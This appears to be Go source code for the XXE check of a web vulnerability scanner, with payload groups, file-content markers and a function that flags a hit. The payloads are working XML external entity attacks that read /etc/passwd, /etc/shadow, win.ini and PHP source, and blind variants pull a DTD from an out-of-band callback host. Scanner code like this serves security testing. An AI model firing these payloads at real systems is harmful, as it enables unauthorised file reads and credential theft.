package activescan

import (
	"strconv"
	"strings"

	"github.com/vexar/vexar/internal/intruder"
	"github.com/vexar/vexar/internal/scanner"
)

// xxeMarkers are file-content signatures proving an external entity read.
var xxeMarkers = []struct {
	literal string
	target  string
}{
	{"root:x:0:0:", "file:///etc/passwd"},
	{"[extensions]", "file:///c:/windows/win.ini"},
	{"PD9waHA", "php://filter read"},
}

// xxeCheck is the Phase-7 XXE slice. It only applies to whole-body XML
// points: DOCTYPE must replace the document, not a text node inside it.
var xxeCheck = Check{
	ID:        "xxe",
	Title:     "XML external entity injection",
	VulnClass: "xxe",
	Severity:  scanner.High,
	Contexts:  []intruder.PayloadContext{intruder.CtxXML},
	Locations: []string{"body"},
	Groups: []ProbeGroup{
		{Level: 1, Role: "xxe", Payloads: []string{
			`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`,
			`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>`,
		}},
		{Level: 2, Role: "xxe", Payloads: []string{
			`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`,
			`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY xxe '%file;'>">%eval;]><foo>&xxe;</foo>`,
			`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]><foo>&xxe;</foo>`,
			`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><foo>&xxe;</foo>`,
		}},
		{Level: 3, Role: "xxeblind", Payloads: []string{
			`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://{{OAST}}/xxe.dtd">%xxe;]><foo>bar</foo>`,
			`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://{{OAST}}/xxe">]><foo>&xxe;</foo>`,
		}},
	},
	Analyze: analyzeXXE,
}

func analyzeXXE(base *ProbeResult, defs []ProbeGroup, cfg Config, groups [][]*ProbeResult, pt InsertionPoint) *Analysis {
	if base == nil || base.Flow == nil {
		return nil
	}
	baseBody := bodyOf(base)
	for g, grp := range defs {
		if grp.Role != "xxe" || g >= len(groups) {
			continue
		}
		for i, r := range groups[g] {
			if r == nil || r.Err != "" || r.Flow == nil {
				continue
			}
			body := bodyOf(r)
			for _, m := range xxeMarkers {
				if !strings.Contains(body, m.literal) || strings.Contains(baseBody, m.literal) {
					continue
				}
				return &Analysis{Found: true, Confidence: "certain", Evidence: flatIndex(groups, g, i),
					Detail: "XXE file-read marker for " + m.target + " (" + strconv.Quote(m.literal) + ") returned for probe " + strconv.Quote(r.Payload) + " at " + pt.Location + "."}
			}
		}
	}
	return nil
}
